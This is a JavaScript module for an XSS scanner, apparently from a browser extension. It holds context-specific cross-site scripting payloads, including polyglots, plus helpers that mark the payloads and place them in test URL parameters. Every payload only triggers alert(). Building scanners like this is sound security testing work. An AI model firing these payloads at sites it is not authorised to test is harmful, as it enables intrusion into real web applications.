/**
 * XSS Detection Module
 * Tests for reflected and DOM-based XSS vulnerabilities
 */

const XSSModule = {
  name: 'XSS Scanner',
  version: '1.0.0',

  // ═══════════════════════════════════════════════════════════
  // XSS PAYLOADS BY CONTEXT
  // ═══════════════════════════════════════════════════════════

  payloads: {
    // Basic detection payloads
    basic: [
      '<script>alert("XSS")</script>',
      '<img src=x onerror=alert("XSS")>',
      '<svg onload=alert("XSS")>',
      '"><script>alert("XSS")</script>',
      "'-alert('XSS')-'",
      '<body onload=alert("XSS")>'
    ],
    
    // HTML body context
    html_body: [
      '<img src=x onerror=alert(1)>',
      '<svg/onload=alert(1)>',
      '<body onload=alert(1)>',
      '<iframe src="javascript:alert(1)">',
      '<math><maction actiontype="statusline#http://google.com" xlink:href="javascript:alert(1)">CLICKME</maction></math>'
    ],
    
    // Attribute context (inside quotes)
    attribute: [
      '" onmouseover="alert(1)',
      "' onmouseover='alert(1)",
      '" onfocus="alert(1)" autofocus="',
      "' onfocus='alert(1)' autofocus='",
      '" onclick="alert(1)',
    ],
    
    // Script context
    script: [
      '</script><script>alert(1)</script>',
      "';alert(1);//",
      '";alert(1);//',
      "'-alert(1)-'",
      '"-alert(1)-"',
      '`-alert(1)-`'
    ],
    
    // URL attribute context (href, src, action)
    url_attribute: [
      'javascript:alert(1)',
      'data:text/html,<script>alert(1)</script>',
      'javascript:alert(String.fromCharCode(88,83,83))'
    ],
    
    // Event handler context
    event_handler: [
      "alert(1)",
      "alert`1`",
      "(alert)(1)",
      "alert(document.domain)"
    ],
    
    // Polyglot (works in multiple contexts)
    polyglot: [
      "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcLiCk=alert() )//",
      "'\"-->]]>*/</script></style></title></textarea></noscript></template></select><img src=x onerror=alert(1)>",
      "'\"><img src=x onerror=alert(1)>"
    ]
  },

  /**
   * Generate unique marker for tracking
   */
  generateMarker() {
    const random = Math.random().toString(36).substring(2, 10);
    return `VULNSCOPE${random}`;
  },

  /**
   * Create payloads with marker
   */
  createPayloadsWithMarker(marker, context = 'basic') {
    const templates = this.payloads[context] || this.payloads.basic;
    
    return templates.map(template => ({
      payload: template.replace(/XSS|1/g, marker),
      template: template,
      context: context,
      marker: marker
    }));
  },

  /**
   * Build test URL with payload in parameter
   */
  buildTestURL(baseURL, paramName, payload) {
    const url = new URL(baseURL);
    url.searchParams.set(paramName, payload);
    return url.toString();
  },

  /**
   * Analyze reflection and determine best payloads
   */
  selectPayloadsForContext(context) {
    switch (context) {
      case 'script':
        return [...this.payloads.script, ...this.payloads.polyglot];
      case 'attribute':
        return [...this.payloads.attribute, ...this.payloads.polyglot];
      case 'url_attribute':
        return this.payloads.url_attribute;
      case 'event_handler':
        return this.payloads.event_handler;
      case 'html_body':
        return [...this.payloads.html_body, ...this.payloads.polyglot];
      default:
        return this.payloads.polyglot;
    }
  }
};

// Export for use in background
if (typeof module !== 'undefined') {
  module.exports = XSSModule;
}